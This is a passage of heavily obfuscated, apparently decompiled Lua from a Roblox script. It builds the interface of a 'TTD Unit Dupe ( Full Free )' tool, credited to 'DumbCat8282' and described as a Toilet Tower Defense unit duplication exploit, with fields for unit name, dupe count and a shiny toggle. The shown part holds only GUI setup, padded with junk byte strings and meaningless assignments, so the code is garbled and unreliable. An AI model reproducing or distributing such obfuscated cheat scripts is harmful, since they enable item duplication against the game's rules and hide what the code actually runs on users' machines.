                    hX[151] = hX[152].new;
                    hX[156] = 22877667551645;
                    hX[152] = hX[151]("Frame");
                    a1, hX[154] = hX[152], "UDim2";
                    hX[153] = Env[hX[154]];
                    hX[157] = 24875184254271;
                    hX[154] = "new";
                    hX[151] = hX[153].new;
                    hX[154], hX[156], hX[155], hX[157] = 1, 0, 0, 34;
                    hX[153] = hX[151](hX[154], hX[155], hX[156], hX[157]);
                    hX[155] = "Color3";
                    hX[154] = Env[hX[155]];
                    hX[155] = "fromRGB";
                    hX[151] = hX[154].fromRGB;
                    hX[155], hX[159], hX[156], hX[182], hX[157] = 15, 3146528523705, 17, "I\x93)+5\xb7\x8ag\xea", 22;
                    hX[154] = hX[151](hX[155], hX[156], hX[157]);
                    hX[155] = hX[153];
                    a1[hX[151]] = hX[155];
                    hX[158], hX[159] = "\xae\xf7q\x14\xb3\x08FL\x17\xb9\x88\xe0\xd2o\xa0\x0b", 14945397152559;
                    hX[155] = hX[154];
                    a1[hX[151]] = hX[155];
                    hX[155] = 0;
                    a1[hX[151]] = hX[155];
                    hX[158], hX[155], hX[159] = "\xb6ƹ\x95\x95\t", true, 15443261463575;
                    a1[hX[151]] = hX[155];
                    hX[155] = 3;
                    a1[hX[151]] = hX[155];
                    hX[155] = r46;
                    hX[156] = "Instance";
                    a1[hX[151]] = hX[155];
                    hX[155] = Env[hX[156]];
                    hX[151] = hX[155].new;
                    hX[159] = 3046833407370;
                    hX[155] = hX[151]("UICorner");
                    s1, hX[159], hX[160] = hX[155], " \xab\x86\x9b\xb7\x89\x92\x06\xad]N\xe4", 10281134248627;
                    hX[158] = "UDim";
                    hX[157] = Env[hX[158]];
                    hX[158] = "new";
                    hX[156] = hX[157].new;
                    hX[158], hX[159] = 0, 12;
                    hX[157] = hX[156](hX[158], hX[159]);
                    hX[159] = "T\xcc\r\xea\xd6\x18";
                    s1[hX[151]] = hX[157];
                    hX[158] = 16679593549399;
                    hX[157], hX[156] = "Instance", a1;
                    s1[hX[151]] = hX[156];
                    hX[156] = Env[hX[157]];
                    hX[151] = hX[156].new;
                    hX[160] = 28310777721727;
                    hX[156] = hX[151]("TextLabel");
                    hX[158], j1 = "UDim2", hX[156];
                    hX[157] = Env[hX[158]];
                    hX[161] = 17886657536137;
                    hX[158] = "new";
                    hX[160], hX[159] = 1, -24;
                    hX[151] = hX[157].new;
                    hX[161], hX[158] = 0, 1;
                    hX[157] = hX[151](hX[158], hX[159], hX[160], hX[161]);
                    hX[159], hX[163] = "UDim2", "\xcct\xa1O\x92}\xf0\xb6\x005";
                    hX[158] = Env[hX[159]];
                    hX[213] = "\xd7|\xf6";
                    hX[162] = 22350734469287;
                    hX[160] = 0;
                    hX[151] = hX[158].fromOffset;
                    hX[159] = 12;
                    hX[158] = hX[151](hX[159], hX[160]);
                    hX[164], hX[160] = "YT\x06tB8\xd9", "Color3";
                    hX[159] = Env[hX[160]];
                    hX[160] = "fromRGB";
                    hX[151] = hX[159].fromRGB;
                    hX[162], hX[161], hX[160] = 250, 246, 244;
                    hX[159] = hX[151](hX[160], hX[161], hX[162]);
                    hX[160] = "Enum";
                    hX[151] = Env[hX[160]];
                    FX = hX[151];
                    hX[161] = FX.Font;
                    hX[160] = hX[161].GothamBold;
                    hX[162] = FX.TextXAlignment;
                    hX[168], hX[167] = 34287125855838, "\x07\x0e\xe2\x04";
                    hX[163] = "Left";
                    hX[161] = hX[162].Left;
                    hX[166], hX[167] = "pr\xf6p", 6879884086403;
                    hX[166], hX[163] = "k\xc6\xfa\x93\xba{\x9f\x1e", hX[157];
                    j1[hX[162]] = hX[163];
                    hX[166], hX[163], hX[167] = ",\xa8\x10\xde-\xd6e\x8a\x0fm\x8c\xfa̖^\x9fJ\xef\t\xfc\x01\t", hX[158], 18917222146665;
                    j1[hX[162]] = hX[163];
                    hX[166], hX[206] = "X\xd42\xa2", 15408701692935;
                    hX[163] = 1;
                    j1[hX[162]] = hX[163];
                    hX[167], hX[168] = "Ul\xb41\x15\xec0\x89\xa0\xd2?<l\xa7n\x1cy\xbdC\xc6\x19P\xb4\xbbc\x1e\x97", 7498570796451;
                    hX[163] = "TTD Unit Dupe ( Full Free )";
                    j1[hX[162]] = "TTD Unit Dupe ( Full Free )";
                    hX[166], hX[163], hX[167] = "\x15\x1a\xe3N\x1a墎", hX[159], 30320439523111;
                    j1[hX[162]] = hX[163];
                    hX[166], hX[163] = "7e\x02\x8d", 11;
                    j1[hX[162]] = hX[163];
                    hX[167], hX[163] = 15579239291990, hX[160];
                    j1[hX[162]] = hX[163];
                    hX[166] = "\xd5n\x13\x8bk\x94w}G%\n\xf6\x8a2";
                    hX[163] = hX[161];
                    j1[hX[162]] = hX[163];
                    hX[167], hX[166] = 20011251688550, "\xdd\x06+Gx\x17";
                    hX[163], hX[166] = 4, "\xf4\xd0X\xee\x17\x05";
                    j1[hX[162]] = hX[163];
                    hX[164], hX[163] = "Instance", a1;
                    j1[hX[162]] = hX[163];
                    hX[163] = Env[hX[164]];
                    hX[162] = hX[163].new;
                    hX[167] = 34956648841109;
                    hX[163] = hX[162]("TextLabel");
                    hX[165] = "UDim2";
                    hX[164] = Env[hX[165]];
                    hX[169], TX = "\xf4BM", hX[163];
                    hX[168] = 2081624081353;
                    hX[165] = "new";
                    hX[166], hX[168], hX[171] = -20, 34, 1057822294508;
                    hX[162] = hX[164].new;
                    hX[165], hX[167], hX[170] = 1, 0, "\x88\x8e\x147\x96\xee\xb21\\I";
                    hX[164] = hX[162](hX[165], hX[166], hX[167], hX[168]);
                    hX[166] = "UDim2";
                    hX[165] = Env[hX[166]];
                    hX[169] = 1057822294508;
                    hX[166] = "fromOffset";
                    hX[162] = hX[165].fromOffset;
                    hX[166], hX[167], q1 = 10, 40, nil;
                    hX[165] = hX[162](hX[166], hX[167]);
                    hX[167] = "Color3";
                    hX[166] = Env[hX[167]];
                    hX[170] = 15215538199469;
                    hX[167] = "fromRGB";
                    hX[168] = 16;
                    hX[162] = hX[166].fromRGB;
                    hX[167], hX[169] = 14, 22;
                    hX[166] = hX[162](hX[167], hX[168], hX[169]);
                    hX[168] = "Color3";
                    hX[167] = Env[hX[168]];
                    hX[168] = "fromRGB";
                    hX[162] = hX[167].fromRGB;
                    hX[168], hX[170], hX[169] = 168, 190, 174;
                    hX[167] = hX[162](hX[168], hX[169], hX[170]);
                    hX[168] = FX.Font;
                    hX[162] = hX[168].GothamMedium;
                    hX[169] = FX.TextXAlignment;
                    hX[175], hX[174] = 25416367910459, "\xdc\xfd\x16\xd1";
                    hX[170] = "Left";
                    hX[168] = hX[169].Left;
                    hX[207], hX[174] = 22805340072315, 34941965156239;
                    P, hX[174], hX[170] = nil, 16671795207763, hX[164];
                    TX[hX[169]] = hX[170];
                    hX[170] = hX[165];
                    TX[hX[169]] = hX[170];
                    hX[173], hX[170] = "+\xeeM\xb2", hX[166];
                    TX[hX[169]] = hX[170];
                    hX[175], hX[174] = 3838157571835, "V\xd4\xe7\xf6p\x1d\x0b\xf8\x13A\x91\x1c\xa3ڠ|V\tLZv\xc9(\x10\x05\xd7\xe8\xfem>\x0e\xefR89N\xfb\xa1\x9e]\xb1\x9f\xa4\x04\x9cF\x91*}O\x9a\xbb\xee\x83\xce\x124\xdb0\x0eC\xec\x8fh\x8b_\x92\xa9ЎOc\x0e\x14\xb4\xe1>";
                    TX[hX[169]] = "Script made by DumbCat8282 For Toilet tower defense unit Duplication Exploits";
                    hX[170] = hX[167];
                    TX[hX[169]] = hX[170];
                    hX[173], hX[174] = "5>\xe8\xd3\xd8h\x1eC", 1631330042615;
                    hX[170], hX[173] = 9, "\x14\xca[\xe8";
                    TX[hX[169]] = hX[170];
                    hX[174], Y1, hX[170], hX[173] = 1768481768247, nil, hX[162], "q(>w\x88I~\xcc\xf3\xd7M";
                    TX[hX[169]] = hX[170];
                    hX[174], hX[170], hX[173] = 734083793237, true, "h>\x00\x8bޠ\xb9\xacщe\t\x14*";
                    TX[hX[169]] = hX[170];
                    hX[170], hX[173] = hX[168], "\xbf\x8d7z\x9a\x8f\xc9\x0c\xd9\x1a\xad\x97\xea\x01\\";
                    TX[hX[169]] = hX[170];
                    hX[170], hX[174], hX[173] = 0, 13732070250746, "iF\xca\x0c\x94D";
                    TX[hX[169]] = hX[170];
                    hX[170] = 3;
                    TX[hX[169]] = hX[170];
                    hX[174], hX[173] = 19651305939902, "\xc5>W\xe3\xa0\x10";
                    hX[170] = r46;
                    TX[hX[169]] = hX[170];
                    hX[171] = "Instance";
                    hX[170] = Env[hX[171]];
                    hX[169] = hX[170].new;
                    hX[175], hX[176] = "\xe6\xd2\xd2\xe5\x07E9\r", 21230641063582;
                    hX[170] = hX[169]("UICorner");
                    qX = hX[170];
                    hX[175] = 12352877680248;
                    hX[173] = 12352877680248;
                    hX[188], hX[173] = 29532028646839, "UDim";
                    hX[172] = Env[hX[173]];
                    hX[176] = 17080607432465;
                    hX[174] = 7;
                    hX[171] = hX[172].new;
                    hX[173] = 0;
                    hX[172] = hX[171](hX[173], hX[174]);
                    qX[hX[169]] = hX[172];
                    hX[178], hX[175] = "\xa2\xc7\xd0&pG\xc5", 7615898930650;
                    hX[174], hX[187] = "\xb3ʄ8&\x98", "\"T\x00";
                    hX[171] = TX;
                    qX[hX[169]] = hX[171];
                    hX[169] = L[hX[42]];
                    hX[174] = "Color3";
                    hX[173] = Env[hX[174]];
                    hX[174] = "fromRGB";
                    hX[172] = hX[173].fromRGB;
                    hX[175], hX[176], hX[174], hX[177] = 38, 48, 34, 1907487015800;
                    hX[173] = {
                        hX[172](hX[174], hX[175], hX[176])
                    };
                    hX[171] = hX[169](TX, T(hX[173]));
                    hX[172], hX[173], hX[210], hX[184] = 8, 8, 20405721212190, 413250896064;
                    hX[169] = r41;
                    hX[171] = hX[169](TX, hX[172], hX[173]);
                    hX[172] = "Instance";
                    hX[171] = Env[hX[172]];
                    hX[177], hX[176] = 26834373636303, "4\xf1\x1d\xc6\xea";
                    hX[169] = hX[171].new;
                    hX[175] = 26834373636303;
                    hX[171] = hX[169]("Frame");
                    hX[173] = "UDim2";
                    r49 = hX[171];
                    hX[172] = Env[hX[173]];
                    hX[176] = 11473512682718;
                    hX[176], hX[174], hX[175] = -86, -20, 1;
                    hX[169] = hX[172].new;
                    hX[173] = 1;
                    hX[172] = hX[169](hX[173], hX[174], hX[175], hX[176]);
                    hX[174] = "UDim2";
                    hX[173] = Env[hX[174]];
                    hX[174] = "fromOffset";
                    hX[169] = hX[173].fromOffset;
                    hX[174], hX[179], hX[175] = 10, 28915997717657, 80;
                    hX[173] = hX[169](hX[174], hX[175]);
                    hX[179], hX[175] = 12531334977227, hX[172];
                    hX[169][hX[174]] = hX[175];
                    hX[175] = hX[173];
                    hX[169][hX[174]] = hX[175];
                    hX[175] = 1;
                    hX[169][hX[174]] = hX[175];
                    hX[179], hX[175] = 11586513802515, 3;
                    hX[169][hX[174]] = hX[175];
                    hX[175] = r46;
                    hX[169][hX[174]] = hX[175];
                    hX[175] = "Instance";
                    hX[174] = Env[hX[175]];
                    hX[169] = hX[174].new;
                    hX[176] = "UDim";
                    hX[174] = hX[169]("UIListLayout");
                    hX[175] = Env[hX[176]];
                    fX = hX[174];
                    hX[178] = "Enum";
                    hX[169] = hX[175].new;
                    hX[176] = 0;
                    hX[177] = 7;
                    hX[175] = hX[169](hX[176], hX[177]);
                    hX[177] = Env[hX[178]];
                    hX[186], hX[182] = 16280508784029, 8091835813560;
                    hX[176] = hX[177].SortOrder;
                    hX[169] = hX[176].LayoutOrder;
                    hX[180] = "\x98\x98\x07\xd9\xe8\xa7\xcd";
                    hX[1] = hX[169];
                    hX[177] = hX[175];
                    fX[hX[176]] = hX[177];
                    hX[180], hX[181] = "\xce,E\x81dۗ.G", 17375145090970;
                    hX[180], hX[181] = "oٜs\xaa\xff", 11929993385395;
                    hX[177] = hX[1];
                    fX[hX[176]] = hX[177];
                    hX[176] = "Parent";
                    hX[177] = r49;
                    fX[hX[176]] = hX[177];
                    hX[177] = 1;
                    hX[176] = function(arg1_17, arg2_17, arg3_17, arg4_17, ...)
                        v10 = Instance.new("Frame");
                        y = arg1_17;
                        v10.LayoutOrder = y;
                        y = UDim2.new(1, 0, 0, 36);
                        v10.Size = y;
                        y = Color3.fromRGB(16, 18, 24);
                        v10.BackgroundColor3 = y;
                        v10.BorderSizePixel = 0;
                        v10.ZIndex = 4;
                        v10.Parent = r49;
                        K = Instance.new("UICorner");
                        K.CornerRadius = UDim.new(0, 8);
                        K.Parent = v10;
                        L[hX[42]](v10, Color3.fromRGB(36, 40, 52));
                        v12 = Instance.new("TextLabel");
                        y = UDim2.new(0, 68, 1, 0);
                        v12.Size = y;
                        y = UDim2.fromOffset(8, 0);
                        v12.Position = y;
                        v12.BackgroundTransparency = 1;
                        y = arg2_17;
                        v12.Text = y;
                        y = Color3.fromRGB(185, 191, 206);
                        v12.TextColor3 = y;
                        v12.TextSize = 10;
                        y = Enum.Font.GothamBold;
                        v12.Font = y;
                        y = Enum.TextXAlignment.Left;
                        v12.TextXAlignment = y;
                        v12.ZIndex = 5;
                        v12.Parent = v10;
                        o = Instance.new("TextBox");
                        y = UDim2.new(1, -82, 0, 26);
                        o.Size = y;
                        y = UDim2.new(0, 76, 0.5, -13);
                        o.Position = y;
                        y = Color3.fromRGB(10, 11, 15);
                        o.BackgroundColor3 = y;
                        o.Text = "";
                        y = arg3_17;
                        o.PlaceholderText = y;
                        y = Color3.fromRGB(110, 116, 132);
                        o.PlaceholderColor3 = y;
                        y = Color3.fromRGB(246, 248, 252);
                        o.TextColor3 = y;
                        y = arg4_17;
                        o.TextSize = y;
                        y = Enum.Font.GothamBold;
                        o.Font = y;
                        o.ClearTextOnFocus = false;
                        y = Enum.TextTruncate.AtEnd;
                        o.TextTruncate = y;
                        y = Enum.TextXAlignment.Left;
                        o.TextXAlignment = y;
                        o.BorderSizePixel = 0;
                        o.ZIndex = 5;
                        o.Parent = v10;
                        a = Instance.new("UICorner");
                        a.CornerRadius = UDim.new(0, 6);
                        a.Parent = o;
                        L[hX[42]](o, Color3.fromRGB(54, 60, 78));
                        r41(o, 6, 6);
                        return o; 
                    end;
                    hX[183], RX, hX[2] = "Q\x9bJ\xbbÂ8\xb2R\x19q\x01C`y\xbb5<IB\x98m\x13c0p\x8aj\xd2\x1b\x85\xac\xfavs\x85\xe3OU\x1cǅP\xba\xa5,\xa4h\xd6", nil, hX[176];
                    hX[180], hX[183] = 9, 20408638317855;
                    hX[176] = hX[2](hX[177], "Unit Name", "Enter unit name (If shiny click the shiny toggle)", hX[180]);
                    hX[182], hX[184] = "\x1e\x1b9 \xabЯ\xdaI~<", 29691867575810;
                    hX[177] = 2;
                    hX[183], hX[216] = "i\x8d\xa9\xfb\xea\xd3\x11I\xad\x05;Lb\xb1", 10430067004152;
                    hX[178] = "Dupe Target";
                    hX[179] = "Enter count...";
                    hX[180], hX[183] = 10, 7980217912964;
                    hX[176] = hX[2](hX[177], "Dupe Target", "Enter count...", hX[180]);
                    hX[178], hX[182] = "Instance", "\xd7U\x92";
                    hX[177] = Env[hX[178]];
                    hX[176] = hX[177].new;
                    hX[181] = 28685592392749;
                    hX[177] = hX[176]("Frame");
                    hX[183], hX[179] = "\xb2\xc9>", "UDim2";
                    hX[178] = Env[hX[179]];
                    hX[3] = hX[177];
                    hX[182] = 27746058678904;
                    hX[182], hX[181], hX[180] = 34, 0, 0;
                    hX[176] = hX[178].new;
                    hX[179] = 1;
                    hX[178] = hX[176](hX[179], hX[180], hX[181], hX[182]);
                    hX[4], hX[180] = hX[178], "Color3";
                    hX[179] = Env[hX[180]];
                    hX[180] = "fromRGB";
                    hX[176] = hX[179].fromRGB;
                    hX[181], hX[182], hX[180] = 18, 24, 16;
                    hX[179] = hX[176](hX[180], hX[181], hX[182]);
                    hX[184], I1 = 22559802370313, nil;
                    hX[5] = hX[179];
                    hX[185], hX[180] = "\xf9\x18\xa8", 3;
                    hX[3][hX[176]] = hX[180];
                    hX[184], hX[183] = 1648292430591, "\xbf^\xe2\x86";
                    hX[183], hX[180], G1 = "d\xab\xd23\xca:\x1e/\x9em\xe4\xf5̗\x80\x01", hX[4], nil;
                    hX[3][hX[176]] = hX[180];
                    hX[184], hX[180], hX[183] = 14562603227773, hX[5], "\xe2\xdf\xe00\xa8HL=\xfa\xc7\xf6\xe1#\xeb\x83";
                    hX[3][hX[176]] = hX[180];
                    hX[184], hX[180] = 3478242920019, 0;
                    hX[3][hX[176]] = hX[180];
                    t1, hX[184], hX[183] = nil, 29380714640753, "\xff~\x8e!DJ";
                    hX[180] = 4;
                    hX[3][hX[176]] = hX[180];
                    hX[181] = "Instance";
                    hX[180] = r49;
                    hX[3][hX[176]] = hX[180];
                    hX[180] = Env[hX[181]];
                    hX[176] = hX[180].new;
                    hX[185], hX[186] = "\xb0@ZR\x9d\x15J\x95", 33209211567208;
                    hX[184] = 33209211567208;
                    hX[180] = hX[176]("UICorner");
                    hX[185] = 16207557025147;
                    hX[184], hX[6] = "ZFi>H?\rs2;?\x8f", hX[180];
                    hX[183] = "UDim";
                    hX[182] = Env[hX[183]];
                    hX[186] = 29532028646839;
                    hX[183] = "new";
                    hX[181] = hX[182].new;
                    hX[183], hX[184] = 0, 8;
                    hX[182] = hX[181](hX[183], hX[184]);
                    hX[6][hX[176]] = hX[182];
                    hX[184], hX[188] = "\xfa\x8f\x1eǾ5", "o\x8cw\xad\xb9\xbb[";
                    P1, hX[185] = nil, 20203348698303;
                    hX[184] = "Color3";
                    hX[181] = hX[3];
                    hX[6][hX[176]] = hX[181];
                    hX[176] = L[hX[42]];
                    hX[183] = Env[hX[184]];
                    hX[184] = "fromRGB";
                    hX[182] = hX[183].fromRGB;
                    hX[186], hX[185], hX[198], hX[184] = 52, 40, 6911186717842, 36;
                    hX[183] = {
                        hX[182](hX[184], hX[185], hX[186])
                    };
                    hX[182] = "Instance";
                    hX[181] = hX[176](hX[3], T(hX[183]));
                    hX[181] = Env[hX[182]];
                    hX[186], hX[189] = "\xe3\x8a\x1b", 520971305202;
                    hX[176] = hX[181].new;
                    hX[221], hX[187] = "y\xa9\x1c", 17020171493109;
                    hX[185] = 17020171493109;
                    hX[188], hX[187] = 2842730792235, "\x7f\xfb\xeb";
                    hX[181] = hX[176]("TextLabel");
                    hX[183], hX[7] = "UDim2", hX[181];
                    hX[182] = Env[hX[183]];
                    hX[183] = "new";
                    hX[186] = 0;
                    hX[176] = hX[182].new;
                    hX[183], hX[185], hX[188], hX[184] = 1, 1, "\xa3\xc4\xe7\x08?o\xd4\xdf\xca\xf2", -66;
                    hX[182] = hX[176](hX[183], hX[184], hX[185], hX[186]);
                    hX[184], hX[8] = "UDim2", hX[182];
                    hX[183] = Env[hX[184]];
                    hX[187] = 520971305202;
                    hX[184] = "fromOffset";
                    hX[185] = 0;
                    hX[176] = hX[183].fromOffset;
                    hX[184], hX[189] = 8, "p^\xb9\xd7t\x86\x86";
                    hX[183] = hX[176](hX[184], hX[185]);
                    hX[9], hX[185] = hX[183], "Color3";
                    hX[184] = Env[hX[185]];
                    hX[185] = "fromRGB";
                    hX[176] = hX[184].fromRGB;
                    hX[187], hX[185], hX[186] = 236, 218, 223;
                    hX[184] = hX[176](hX[185], hX[186], hX[187]);
                    hX[185] = "Enum";
                    hX[176] = Env[hX[185]];
                    hX[10] = hX[184];
                    hX[11] = hX[176];
                    hX[186] = hX[11].Font;
                    hX[191], hX[192] = "\xb2\"\xcb\x11\xeb\xc8< \x05K", 9473018007867;
                    hX[185] = hX[186].GothamBold;
                    hX[12] = hX[185];
                    hX[187] = hX[11].TextXAlignment;
                    hX[192], hX[193] = "\xdbxP\xd7", 25865697832716;
                    hX[188] = "Left";
                    hX[192], hX[191] = 1020720792027, "\x9c\x86\x029";
                    hX[186] = hX[187].Left;
                    hX[13] = hX[186];
                    hX[192], hX[188] = 32768541703067, hX[8];
                    hX[7][hX[187]] = hX[188];
                    hX[188] = hX[9];
                    hX[7][hX[187]] = hX[188];
                    U1, hX[192] = nil, 31671653235100;
                    hX[191], hX[188], hX[192] = "?\x02\xa6\xfc", 1, 1433971688091;
                    hX[7][hX[187]] = hX[188];
                    hX[9], AX = nil, nil;
                    hX[188] = "Shiny Unit";
                    hX[7][hX[187]] = "Shiny Unit";
                    hX[192], hX[191] = 26179148722078, "\xc5\xc3\x03q\x92\xd4W\xf5d\xdc";
                    hX[188], hX[192] = hX[10], 9414189617439;
                    hX[7][hX[187]] = hX[188];
                    hX[191] = "|\xde\xfck9]\xf9\x1f";
                    hX[188] = 10;
                    hX[7][hX[187]] = hX[188];
                    hX[191], hX[192] = "\xa0V\x98\xbb", 11494028203240;
                    hX[192], hX[191], hX[188], hX[193] = 18740835295766, "\x16q\xdb\xd2N\xc2\x0cM\x16\xb1\xf8\xa3\xa8\xa2", hX[12], "\xb1\xbc\x84";
                    hX[7][hX[187]] = hX[188];
                    hX[191], hX[188], hX[192] = "\x9f@\xf9\xf3X\xfb", hX[13], 15312794983386;
                    hX[7][hX[187]] = hX[188];
                    hX[192], hX[1] = 34053830573553, nil;
                    hX[188], hX[191] = 5, "\xc4)\xe0\xcf\x077";
                    hX[7][hX[187]] = hX[188];
                    hX[189], hX[188] = "Instance", hX[3];
                    hX[7][hX[187]] = hX[188];
                    hX[188] = Env[hX[189]];
                    hX[187] = hX[188].new;
                    hX[192] = 3212833834456;
                    hX[188] = hX[187]("TextButton");
                    r50 = hX[188];
                    hX[190] = "UDim2";
                    hX[189] = Env[hX[190]];
                    hX[190] = "fromOffset";
                    hX[187] = hX[189].fromOffset;
                    hX[190], hX[191] = 42, 20;
                    hX[189] = hX[187](hX[190], hX[191]);
                    hX[15], hX[191] = hX[189], "UDim2";
                    hX[190] = Env[hX[191]];
                    hX[194] = 23867370646378;
                    hX[191] = "new";
                    hX[193] = 0.5;
                    hX[187] = hX[190].new;
                    hX[194], hX[192], hX[191] = -10, -50, 1;
                    hX[190] = hX[187](hX[191], hX[192], hX[193], hX[194]);
                    hX[192], hX[196], hX[16], hX[215] = "Color3", "\x9e\x06Ժ\xc6m\x0e", hX[190], "\xd5p\x82+\x1d.F";
                    hX[191] = Env[hX[192]];
                    hX[192] = "fromRGB";
                    hX[193] = 29;
                    hX[187] = hX[191].fromRGB;
                    hX[192], hX[194] = 26, 38;
                    hX[191] = hX[187](hX[192], hX[193], hX[194]);
                    hX[17] = hX[191];
                    hX[193], hX[197] = hX[15], 21892210124754;
                    hX[187][hX[192]] = hX[193];
                    hX[193], S1, hX[197] = hX[16], nil, 13616733411524;
                    hX[187][hX[192]] = hX[193];
                    i1, hX[196] = nil, "\xa9\x10\xb6\x9ajRm\xeaW{\xeeOCJ\x18n";
                    hX[193] = hX[17];
                    hX[187][hX[192]] = hX[193];
                    hX[193] = "";
                    hX[187][hX[192]] = "";
                    hX[193], hX[196] = false, "\x81`b\xc0f\xd87\xe5\x8f*6\xaeT\xedC";
                    hX[187][hX[192]] = hX[193];
                    hX[193], hX[197] = 0, 23931358210951;
                    hX[187][hX[192]] = hX[193];
                    hX[16], hX[196] = nil, "\xc4\xeb\"\xae\x88\xfd";
                    hX[193] = 5;
                    hX[187][hX[192]] = hX[193];
                    hX[197], hX[196] = 8116238110403, "\x18t\x9e\n1\xca";
                    hX[193] = hX[3];
                    hX[187][hX[192]] = hX[193];
                    hX[193] = "Instance";
                    hX[192] = Env[hX[193]];
                    hX[187] = hX[192].new;
                    hX[197], hX[198] = "\xa3ʩI\x94\xb4\xc8g", 31413141207331;
                    hX[196] = " \x95yҰ\x16R\xd0\xf7\x13\xcd0";
                    hX[192] = hX[187]("UICorner");
                    hX[197], hX[18] = 9432356622632, hX[192];
                    hX[195] = "UDim";
                    hX[194] = Env[hX[195]];
                    hX[198] = 3179546019272;
                    hX[197], k1, hX[196], hX[11] = 7557511237055, nil, 999, nil;
                    hX[193] = hX[194].new;
                    hX[195] = 0;
                    hX[194] = hX[193](hX[195], hX[196]);
                    hX[18][hX[187]] = hX[194];
                    hX[193] = r50;
                    hX[18][hX[187]] = hX[193];
                    hX[187] = L[hX[42]];
                    hX[194] = r50;
                    hX[197] = "Color3";
                    hX[196] = Env[hX[197]];
                    hX[197] = "fromRGB";
                    hX[195] = hX[196].fromRGB;
                    hX[199], hX[197], hX[198] = 82, 58, 64;
                    hX[196] = {
                        hX[195](hX[197], hX[198], hX[199])
                    };
                    hX[193] = hX[187](hX[194], T(hX[196]));
                    L[hX[14]] = hX[193];
                    hX[199], hX[200], hX[195] = "\xcb\"|", 4200266811299, "Instance";
                    hX[194] = Env[hX[195]];
                    hX[199], hX[200] = "\xe7^\xfeֺ", 5141680834906;
                    hX[187] = hX[194].new;
                    hX[198] = 5141680834906;
                    hX[194] = hX[187]("Frame");
                    L[hX[19]] = hX[194];
                    hX[196] = "UDim2";
                    hX[195] = Env[hX[196]];
                    hX[199] = 31785335601617;
                    hX[197] = 14;
                    hX[187] = hX[195].fromOffset;
                    hX[196] = 14;
                    hX[195] = hX[187](hX[196], hX[197]);
                    hX[21], hX[197] = hX[195], "UDim2";
                    hX[196] = Env[hX[197]];
                    hX[204], hX[201] = 26725703135389, "ޫ\xd8";
                    hX[200] = 5634238515775;
                    hX[197] = "new";
                    hX[202], hX[200], hX[198] = "\xf9g,\xb1i\xff\xb9", -7, 3;
                    hX[187] = hX[196].new;
                    hX[197], hX[199] = 0, 0.5;
                    hX[196] = hX[187](hX[197], hX[198], hX[199], hX[200]);
                    hX[22], hX[198] = hX[196], "Color3";
                    hX[197] = Env[hX[198]];
                    hX[198] = "fromRGB";
                    hX[187] = hX[197].fromRGB;
                    hX[203], hX[198], hX[199], hX[200] = 22780112218479, 168, 174, 190;
                    hX[197] = hX[187](hX[198], hX[199], hX[200]);
                    hX[23], hX[202] = hX[197], "\x031\x18\xee";
                    hX[203], hX[199] = 15048428133215, hX[21];
                    hX[187][hX[198]] = hX[199];
                    hX[199] = hX[22];
                    hX[187][hX[198]] = hX[199];
                    hX[202], hX[203] = "L\x85밀\x1d\x10,\r\x02\xc0\r\xf4V\x84\xa4", 34628516953853;
                    CX, hX[199], hX[2] = nil, hX[23], nil;
                    hX[187][hX[198]] = hX[199];
                    hX[199] = 0;
                    hX[187][hX[198]] = hX[199];
                    hX[23], hX[203] = nil, 30361223116602;
                    hX[199] = 6;
                    hX[187][hX[198]] = hX[199];
                    hX[199] = r50;
                    hX[187][hX[198]] = hX[199];
                    hX[199] = "Instance";
                    hX[198] = Env[hX[199]];
                    hX[187] = hX[198].new;
                    hX[204], hX[203] = 33574056951058, "\xb9B\xf4\xf7\x81j0\xe6";
                    hX[198] = hX[187]("UICorner");
                    hX[201] = "UDim";
                    hX[200] = Env[hX[201]];
                    hX[202] = 999;
                    hX[199] = hX[200].new;
                    hX[201] = 0;
                    hX[200] = hX[199](hX[201], hX[202]);
                    hX[24][hX[187]] = hX[200];
                    hX[202], hX[206], hX[203] = "TL\x04Y\xd2\x0c", 9415594643744, 30983233337435;
                    hX[201] = 30983233337435;
                    hX[199] = L[hX[19]];
                    hX[24][hX[187]] = hX[199];
                    hX[200] = "Instance";
                    hX[199] = Env[hX[200]];
                    hX[204], hX[205] = "f\xa0\x85Y\xd4", 2116539712473;
                    hX[187] = hX[199].new;
                    hX[203] = 2116539712473;
                    hX[205], hX[8] = "\x8b_\x89", nil;
                    hX[199] = hX[187]("Frame");
                    hX[25], hX[201] = hX[199], "UDim2";
                    hX[200] = Env[hX[201]];
                    hX[204] = 9415594643744;
                    hX[201] = "new";
                    hX[202] = 0;
                    hX[187] = hX[200].new;
                    hX[203], hX[204], hX[201], hX[205] = 0, 36, 1, 30334090458925;
                    hX[200] = hX[187](hX[201], hX[202], hX[203], hX[204]);
                    hX[26], hX[204], A1 = hX[200], "IQ<\x1f\xad\xd1\xc7}\xb7\xaf\xb2", nil;
                    hX[205], hX[204] = 9027726430315, "y\xc9#d";
                    hX[201] = 4;
                    hX[25][hX[187]] = hX[201];
                    hX[204] = "\x9exN^E%\x85A]AIE>9\x17FV/t\xc5\x1f\x07";
                    hX[201] = hX[26];
                    hX[25][hX[187]] = hX[201];
                    hX[17], hX[205] = nil, 14689101961912;
                    hX[204], hX[201] = "4\x06\xac}ZI", 1;
                    hX[25][hX[187]] = hX[201];
                    hX[201], hX[209], hX[204] = 4, 32237696694947, "\xbf\x06oY2H";
                    hX[25][hX[187]] = hX[201];
                    hX[206], hX[205] = "0\x01[", 32959084641267;
                    hX[201] = r49;
                    hX[25][hX[187]] = hX[201];
                    hX[202] = "Instance";
                    hX[201] = Env[hX[202]];
                    hX[187] = hX[201].new;
                    hX[206], hX[219] = "9ߞuѣ\xf9q\xaf4", ".\xe8y/";
                    hX[205] = 17226175176533;
                    FX, hX[207] = nil, "\t\xf6W";
                    hX[201] = hX[187]("TextButton");
                    L[hX[20]] = hX[201];
                    hX[203] = "UDim2";
                    hX[202] = Env[hX[203]];
                    hX[206] = 29187853743383;
                    hX[203] = "new";
                    hX[187] = hX[202].new;
                    hX[208], hX[204], hX[206], hX[203], hX[205] = "\n\xd2\x05\x1b\x93#\x88", -3, 0, .44, 1;
                    hX[202] = hX[187](hX[203], hX[204], hX[205], hX[206]);
                    hX[204], hX[28] = "Color3", hX[202];
                    hX[203] = Env[hX[204]];
                    hX[207] = 32237696694947;
                    hX[204] = "fromRGB";
                    hX[187] = hX[203].fromRGB;
                    hX[209], hX[206], hX[204], hX[205] = "\x80u\x1b(>\xcc\x7f", 34, 22, 25;
                    hX[203] = hX[187](hX[204], hX[205], hX[206]);
                    hX[29], hX[205] = hX[203], "Color3";
                    hX[204] = Env[hX[205]];
                    hX[207], x1 = 228, nil;
                    hX[205] = "fromRGB";
                    hX[187] = hX[204].fromRGB;
